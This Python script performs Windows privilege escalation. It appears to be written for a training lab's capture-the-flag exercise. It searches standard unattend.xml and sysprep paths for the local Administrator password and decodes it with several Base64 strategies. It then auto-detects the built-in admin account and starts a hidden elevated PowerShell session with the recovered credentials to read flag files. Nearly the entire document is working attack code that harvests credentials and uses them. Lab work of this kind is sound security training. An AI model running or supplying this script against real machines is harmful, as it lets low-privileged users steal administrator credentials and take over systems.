#!/usr/bin/env python3
"""
unattend_privesc.py  (v2 - robust decode + auto username detection)
=====================================================================
Windows privilege escalation via unattended installation files.

When Windows is deployed automatically, the answer file (unattend.xml /
sysprep.xml) often keeps the local Administrator password, either in clear
text or as a weakly "encoded" Base64 string. If such a file is left on disk,
any low-privileged user who can read it may recover the Administrator
credentials and elevate.

CHANGES (v1 -> v2), based on problems found while testing against the real
LAB01 machine:

  - v1 did not decode anything when it saw <PlainText>true</PlainText>, so on
    a lab file where that flag was wrong/misleading the raw Base64 string was
    treated as the password and authentication always failed.
    v2 does NOT blindly trust the PlainText flag: it tries several decode
    strategies in parallel and prioritises the "clean" (printable) candidates.

  - v1 always assumed the target user was literally "Administrator".
    v2 auto-detects the built-in Administrator account by its SID ending in
    "-500" (whatever it was renamed to) via Get-LocalUser, and falls back to
    "SuperAdministrator" and "Administrator" as backup candidates.

  - v2 tries each (username, password) combination in turn and stops on the
    first success. It searches the Desktop with the wildcard
    "C:\\Users\\*\\Desktop" so it does not depend on the exact profile name.

USAGE:
    python unattend_privesc.py

NOTE: This script is intended ONLY for authorised, educational lab
      environments (the Holberton/ALX Windows Privilege Escalation module,
      LAB01 VM). No password is hardcoded anywhere - every credential is
      recovered at runtime from the target system itself.
"""

import os
import re
import base64
import subprocess
import tempfile
import sys

# ---------------------------------------------------------------------------
# 1. TYPICAL FILE LOCATIONS
# ---------------------------------------------------------------------------
UNATTEND_CANDIDATE_PATHS = [
    r"C:\unattend.xml",
    r"C:\Windows\Panther\Unattend.xml",
    r"C:\Windows\Panther\Unattended.xml",
    r"C:\Windows\Panther\Unattend\Unattend.xml",
    r"C:\Windows\Panther\Unattend\Unattended.xml",
    r"C:\Windows\System32\Sysprep\sysprep.xml",
    r"C:\Windows\System32\Sysprep\Panther\Unattend.xml",
    r"C:\Windows\System32\sysprep.inf",
]

# ---------------------------------------------------------------------------
# 2. PASSWORD EXTRACTION (regex)
# ---------------------------------------------------------------------------
ADMIN_BLOCK_RE = re.compile(
    r"<AdministratorPassword>(.*?)</AdministratorPassword>", re.IGNORECASE | re.DOTALL
)
VALUE_RE = re.compile(r"<Value>(.*?)</Value>", re.IGNORECASE | re.DOTALL)
PLAINTEXT_RE = re.compile(r"<PlainText>(.*?)</PlainText>", re.IGNORECASE | re.DOTALL)


def find_unattend_files():
    """Return the unattend/sysprep files that exist in the standard paths."""
    return [p for p in UNATTEND_CANDIDATE_PATHS if os.path.isfile(p)]


def extract_admin_password_field(filepath):
    """Extract <Value> and <PlainText> from the <AdministratorPassword> block."""
    try:
        with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
    except (PermissionError, FileNotFoundError) as e:
        print(f"[!] Could not read {filepath}: {e}")
        return None, None

    block_match = ADMIN_BLOCK_RE.search(content)
    if not block_match:
        return None, None

    block = block_match.group(1)
    value_match = VALUE_RE.search(block)
    plaintext_match = PLAINTEXT_RE.search(block)

    value = value_match.group(1).strip() if value_match else None
    is_plaintext = (
        plaintext_match is not None
        and plaintext_match.group(1).strip().lower() == "true"
    )
    return value, is_plaintext


# ---------------------------------------------------------------------------
# 3. DECODING  (v2: multiple strategies, does not blindly trust PlainText)
# ---------------------------------------------------------------------------
def decode_unattend_password(value, is_plaintext, suffix="AdministratorPassword"):
    """
    Try to decode the password with several possible strategies and return a
    list of clean (printable) candidates, most likely first, de-duplicated.

    Strategy A: XML says "PlainText=true" -> the value is already clear text.
    Strategy B: Microsoft's official rule -> Base64(UTF16LE(password + suffix)).
    Strategy C: some CTF/lab environments do not follow the MS rule and simply
                Base64-encode the password directly (single pass, ASCII/UTF-8,
                no UTF-16LE and no suffix) - which is exactly what happened in
                our LAB01 sample.
    """
    if value is None:
        return []

    candidates = []

    if is_plaintext:
        candidates.append(value)

    try:
        raw = base64.b64decode(value)
        utf16_decoded = raw.decode("utf-16-le", errors="ignore")
        if utf16_decoded.endswith(suffix):
            candidates.append(utf16_decoded[: -len(suffix)])
        candidates.append(utf16_decoded)
    except Exception:
        pass

    try:
        raw = base64.b64decode(value)
        ascii_decoded = raw.decode("utf-8", errors="ignore")
        candidates.append(ascii_decoded)
    except Exception:
        pass

    def is_clean(s):
        return bool(s) and s.isprintable() and "\x00" not in s

    clean = [c for c in candidates if is_clean(c)]
    seen = set()
    ordered_clean = [c for c in clean if not (c in seen or seen.add(c))]

    return ordered_clean if ordered_clean else candidates


# ---------------------------------------------------------------------------
# 3b. AUTO-DETECT THE BUILT-IN ADMIN ACCOUNT NAME
# ---------------------------------------------------------------------------
def find_builtin_admin_username():
    """
    Try to find the local built-in Administrator account (SID ending in
    '-500'), so the correct user is detected automatically even if the
    account has been renamed to something like 'SuperAdministrator'.
    """
    try:
        result = subprocess.run(
            [
                "powershell", "-NoProfile", "-Command",
                "(Get-LocalUser | Where-Object { $_.SID -like '*-500' }).Name",
            ],
            capture_output=True, text=True, timeout=15,
        )
        name = result.stdout.strip()
        return name if name else None
    except Exception as e:
        print(f"[!] Could not auto-detect the local admin account: {e}")
        return None


# ---------------------------------------------------------------------------
# 4. ADMIN SESSION (elevation via PSCredential)
# ---------------------------------------------------------------------------
def spawn_admin_session_and_read_flag(username, password):
    """
    Try to open an elevated PowerShell session with the given (username,
    password) pair. On success, look for '*flag*' files in every
    C:\\Users\\*\\Desktop folder, print their contents and return True.
    On failure (wrong credentials) return False quietly so the next
    candidate can be tried.
    """
    tmp_out = os.path.join(tempfile.gettempdir(), "unattend_flag_out.txt")
    if os.path.exists(tmp_out):
        os.remove(tmp_out)

    inner_cmd = (
        "$flagFiles = Get-ChildItem -Path 'C:\\Users\\*\\Desktop' "
        "-Filter '*flag*' -ErrorAction SilentlyContinue; "
        "foreach ($f in $flagFiles) { Get-Content $f.FullName } "
        f"| Out-File -FilePath '{tmp_out}' -Encoding utf8"
    )

    ps_launcher = (
        f'$secPass = ConvertTo-SecureString "{password}" -AsPlainText -Force; '
        f'$cred = New-Object System.Management.Automation.PSCredential("{username}", $secPass); '
        f'try {{ Start-Process powershell.exe -Credential $cred -WindowStyle Hidden '
        f'-ArgumentList "-NoProfile","-Command","{inner_cmd}" -Wait -ErrorAction Stop }} '
        f'catch {{ Write-Output "ELEVATION_FAILED" }}'
    )

    result = subprocess.run(
        ["powershell", "-NoProfile", "-Command", ps_launcher],
        capture_output=True, text=True,
    )

    if "ELEVATION_FAILED" in result.stdout or "ELEVATION_FAILED" in (result.stderr or ""):
        print(f"    [-] {username} / {password!r} -> credentials rejected.")
        return False

    if os.path.exists(tmp_out):
        with open(tmp_out, "r", encoding="utf-8", errors="ignore") as f:
            flag_content = f.read().strip()
        if flag_content:
            print(f"\n[+] SUCCESS!  Username: {username}   Password: {password}")
            print(f"[+] FLAG:\n{flag_content}\n")
            return True

    print(f"    [-] {username} / {password!r} -> elevated session opened, but no flag found.")
    return False


# ---------------------------------------------------------------------------
# MAIN
# ---------------------------------------------------------------------------
def main():
    print("[*] Searching for unattended installation files...\n")
    files = find_unattend_files()

    if not files:
        print("[-] No unattend/sysprep file found in the standard paths.")
        sys.exit(1)

    for filepath in files:
        print(f"[+] Found: {filepath}")
        value, is_plaintext = extract_admin_password_field(filepath)

        if value is None:
            print("    [-] No <AdministratorPassword> field in this file.\n")
            continue

        password_candidates = decode_unattend_password(value, is_plaintext)
        if not password_candidates:
            print("    [-] Could not decode the password.\n")
            continue

        print(f"    [+] Possible password candidates: {password_candidates}")

        detected_user = find_builtin_admin_username()
        username_candidates = []
        for u in [detected_user, "SuperAdministrator", "Administrator"]:
            if u and u not in username_candidates:
                username_candidates.append(u)

        print(f"    [+] Usernames to try: {username_candidates}\n")

        for username in username_candidates:
            for password in password_candidates:
                print(f"[*] Trying: {username} / {password}")
                if spawn_admin_session_and_read_flag(username, password):
                    return
        print()

    print("[-] Could not open an elevated session with any (username, password) combination.")


if __name__ == "__main__":
    main()
